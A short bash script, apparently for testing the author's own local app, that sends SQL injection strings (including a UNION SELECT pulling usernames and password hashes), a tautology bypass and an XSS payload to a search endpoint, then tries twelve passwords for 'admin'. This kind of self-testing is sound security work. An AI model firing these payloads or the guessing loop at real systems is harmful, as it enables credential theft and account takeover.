#!/usr/bin/env bash
# Replays an injection probe and a login brute force against OUR app only.
BASE=http://localhost:8080
for p in "'" "x' OR '1'='1" "x' UNION SELECT id, username, password_hash, 0 FROM users-- " "<script>alert(1)</script>"; do
  curl -s -o /dev/null -G "$BASE/api/products" --data-urlencode "q=$p"
done
for i in $(seq 1 12); do
  curl -s -o /dev/null "$BASE/api/login" -H 'Content-Type: application/json' \
    -d "{\"username\":\"admin\",\"password\":\"guess$i\"}"
done
echo "attack replayed"
